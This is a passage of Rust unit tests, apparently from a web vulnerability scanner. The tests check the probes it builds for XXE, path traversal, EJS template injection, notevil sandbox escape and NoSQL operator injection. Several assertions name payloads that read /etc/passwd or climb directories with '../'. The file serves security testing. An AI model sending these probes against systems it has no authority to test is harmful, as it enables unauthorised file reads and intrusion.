            .into_iter()
            .find(|a| content_type(a) == Some("text/plain"))
            .unwrap();
        let twin = benign_from_verified_xxe(&verified).unwrap();
        assert_eq!(twin.target, verified.target);
        assert_eq!(content_type(&twin), Some("text/plain"));
        assert_eq!(twin.body.as_deref(), Some(XXE_BENIGN_DOCUMENT));
        // A document inside a JSON field is no raw body: the probe's own control applies.
        let mut field = probe(VulnClass::Xxe, "/feed", Entry::Body(Some("xml".to_owned())));
        field.method = Method::Post;
        let in_field = &attempts(&field, &canary, 1)[0];
        assert!(benign_from_verified_xxe(in_field).is_none());
    }

    /// A document that a route takes as a file: a form with that file, by the field of the route or
    /// the usual ones, and the same form with a harmless document for the controls.
    #[test]
    fn an_xxe_document_can_be_an_uploaded_file() {
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(VulnClass::Xxe, "/feed", Entry::Body(None));
        p.method = Method::Post;
        let form = |fields: &[&str]| {
            Some(MultipartForm {
                fields: Vec::new(),
                file_fields: Vec::new(),
                document: Some(super::super::plan::Document {
                    name: "jsspector.xml".to_owned(),
                    fields: fields.iter().map(|&f| f.to_owned()).collect(),
                }),
            })
        };
        p.multipart = form(&["feed"]);
        p.siblings = vec![("note".to_owned(), "n".to_owned())];
        let sent = attempts(&p, &canary, 1);
        assert_eq!(sent.len(), 3);
        let body = sent[0].body.as_deref().unwrap();
        assert!(
            content_type(&sent[0])
                .unwrap()
                .starts_with("multipart/form-data")
        );
        let head =
            "name=\"feed\"; filename=\"jsspector.xml\"\r\nContent-Type: text/xml\r\n\r\n<?xml";
        assert!(body.contains(head), "{body}");
        assert!(body.contains("file:///etc/passwd"), "{body}");
        assert!(body.contains("name=\"note\"\r\n\r\nn\r\n"), "{body}");
        let twin = benign_from_verified_xxe(&sent[0]).unwrap();
        assert_eq!(twin.headers, sent[0].headers);
        for control in [twin.body.as_deref(), benign(&p).body.as_deref()] {
            let control = control.unwrap();
            assert!(control.contains(XXE_BENIGN_DOCUMENT), "{control}");
            assert!(control.contains("filename=\"jsspector.xml\""), "{control}");
            assert!(!control.contains("<!"), "{control}");
            assert!(control.ends_with("--\r\n"), "{control}");
        }
        p.multipart = form(&["file", "upload"]);
        assert_eq!(attempts(&p, &canary, 1).len(), 6);
    }

    /// What proves that code left `notevil` is an effect in the program: a sum is what it is for.
    #[test]
    fn code_for_notevil_has_to_get_out_of_it() {
        let canary = Canary::new("tok".to_owned());
        let mut p = probe(
            VulnClass::CodeInjection,
            "/order",
            Entry::Body(Some("lines".to_owned())),
        );
        p.method = Method::Post;
        let sums = |p: &Probe| {
            let sent = attempts(p, &canary, 1).into_iter();
            sent.filter(|a| matches!(a.signal, Signal::ComputedResponse { .. }))
                .count()
        };
        assert!(sums(&p) > 0);
        p.through = Through::Notevil;
        assert_eq!(sums(&p), 0);
        let sent = attempts(&p, &canary, 1);
        assert_eq!(sent.len(), 3);
        assert!(matches!(sent[2].signal, Signal::FileWritten(_)));
        for attempt in &sent {
            let body = json(attempt.body.as_deref());
            let code = body["lines"].as_str().unwrap();
            assert!(code.contains("getOwnPropertyDescriptor"), "{code}");
        }
    }

    /// A layout is a file with an ending, below the folder of the views.
    #[test]
    fn a_layout_climbs_from_the_views_to_a_file_with_an_ending() {
        let canary = Canary::new("tok".to_owned());
        let layout = Entry::Body(Some("layout".to_owned()));
        let mut p = probe(VulnClass::PathTraversal, "/page", layout);
        p.method = Method::Post;
        p.through = Through::PageLayout;
        let sent = attempts(&p, &canary, 1);
        assert!(!sent.is_empty());
        for attempt in &sent {
            let body = json(attempt.body.as_deref());
            let path = body["layout"].as_str().unwrap();
            assert!(path.starts_with("../../../"), "{path}");
            assert!(path.contains("tmp/jss-canary-read."), "{path}");
            assert_eq!(attempt.signal, Signal::InResponse);
        }
    }

    /// The options of EJS stand below Express's own settings, and take more than one of them.
    #[test]
    fn an_option_of_ejs_carries_code_beside_the_one_that_uses_it() {
        let canary = Canary::new("tok".to_owned());
        let option = |name: &str| format!("/settings/view options/{name}");
        let mut p = probe(
            VulnClass::TemplateInjection,
            "/page",
            Entry::Body(Some(option("escapeFunction"))),
        );
        p.method = Method::Post;
        p.through = Through::EjsOption;
        p.siblings = vec![(option("client"), "true".to_owned())];
        let sent = attempts(&p, &canary, 1);
        assert_eq!(sent.len(), 2);
        let body = json(sent[1].body.as_deref());
        let options = &body["settings"]["view options"];
        let code = options["escapeFunction"].as_str().unwrap();
        assert!(code.starts_with("1;return "), "{code}");
        assert!(code.contains("/etc/passwd"), "{code}");
        assert!(!options["client"].is_null(), "{body}");
        p.method = Method::Get;
        p.entry = Entry::Query(option("escapeFunction"));
        let target = &attempts(&p, &canary, 1)[1].target;
        let decoded = percent_decoded(target);
        assert!(
            decoded.contains("settings[view options][escapeFunction]=1;return ")
                && decoded.contains("settings[view options][client]=true"),
            "{decoded}"
        );
    }

    fn json(text: Option<&str>) -> serde_json::Value {
        serde_json::from_str(text.unwrap()).unwrap()
    }

    #[test]
    fn a_nested_field_is_sent_inside_its_object() {
        use serde_json::json;
        let body = |name: &str| Entry::Body(Some(name.to_owned()));
        let mut p = probe(VulnClass::PathTraversal, "/a", body("/options/dir"));
        p.method = Method::Post;
        p.siblings = vec![
            ("options".to_owned(), r#"{"mode":"a"}"#.to_owned()),
            ("id".to_owned(), "7".to_owned()),
        ];
        let sent = benign_with_value(&p, "x");
        assert_eq!(
            json(sent.body.as_deref()),
            json!({"options": {"dir": "x", "mode": "a"}, "id": 7})
        );
        assert_eq!(
            json(without_value(&p).unwrap().body.as_deref()),
            json!({"options": {"mode": "a"}, "id": 7})
        );
        assert_eq!(
            urlencoded_twin(&sent).unwrap().body.as_deref(),
            Some("id=7&options%5Bdir%5D=x&options%5Bmode%5D=a")
        );
        // In a form.
        p.multipart = Some(super::super::plan::MultipartForm {
            fields: vec!["options".to_owned()],
            file_fields: Vec::new(),
            document: None,
        });
        let form = benign_with_value(&p, "x").body.unwrap();
        assert!(
            form.contains("name=\"options[dir]\"\r\n\r\nx\r\n"),
            "{form}"
        );
        assert!(!form.contains("name=\"options\""), "{form}");
        // A list, and an object as JSON text.
        p.multipart = None;
        p.siblings.clear();
        p.entry = body("/files/0/path");
        let sent = benign_with_value(&p, "x").body;
        assert_eq!(json(sent.as_deref()), json!({"files": [{"path": "x"}]}));
        p.entry = body("/filter/{}/dir");
        let sent = benign_with_value(&p, "jss-1/x");
        assert_eq!(
            json(sent.body.as_deref()),
            json!({"filter": r#"{"dir":"jss-1/x"}"#})
        );
        // A control differs in the value alone.
        let control = replace_value_containing(&sent, "jss-1", "y", Signal::InResponse).unwrap();
        assert_eq!(
            json(control.body.as_deref()),
            json!({"filter": r#"{"dir":"y"}"#})
        );
    }

    #[test]
    fn a_nested_parameter_is_sent_as_a_query_has_it() {
        let query = |name: &str| Entry::Query(name.to_owned());
        let mut p = probe(VulnClass::PathTraversal, "/a", query("/filter/dir"));
        p.siblings = vec![("id".to_owned(), "7".to_owned())];
        assert_eq!(
            benign_with_value(&p, "x").target,
            "/a?filter%5Bdir%5D=x&id=7"
        );
        assert_eq!(without_value(&p).unwrap().target, "/a?id=7");
        p.siblings.clear();
        p.entry = query("/filter/{}/dir");
        let sent = benign_with_value(&p, "jss-1/x");
        assert_eq!(sent.target, "/a?filter=%7B%22dir%22%3A%22jss-1%2Fx%22%7D");
        let control = replace_value_containing(&sent, "jss-1", "y", Signal::InResponse).unwrap();
        assert_eq!(control.target, "/a?filter=%7B%22dir%22%3A%22y%22%7D");
    }

    #[test]
    fn an_operator_stands_where_the_nested_field_is() {
        use serde_json::json;
        let entry = Entry::Body(Some("/login/email".to_owned()));
        let mut p = probe(VulnClass::NosqlInjection, "/a", entry);
        p.method = Method::Post;
        p.siblings = vec![("login".to_owned(), r#"{"pin":1}"#.to_owned())];
        let cases = nosql_cases(&p, &Canary::new("jsstest".to_owned()), 1);
        let sent = json(cases[0].match_all.body.as_deref());
        assert_eq!(
            sent,
            json!({"login": {"email": {"$ne": cases[0].absent}, "pin": 1}})
        );
        p.siblings.clear();
        p.entry = Entry::Query("/login/email".to_owned());
        let cases = nosql_cases(&p, &Canary::new("jsstest".to_owned()), 1);
        let target = format!("/a?login%5Bemail%5D%5B%24ne%5D={}", cases[0].absent);
        assert_eq!(cases[0].match_all.target, target);
    }
}
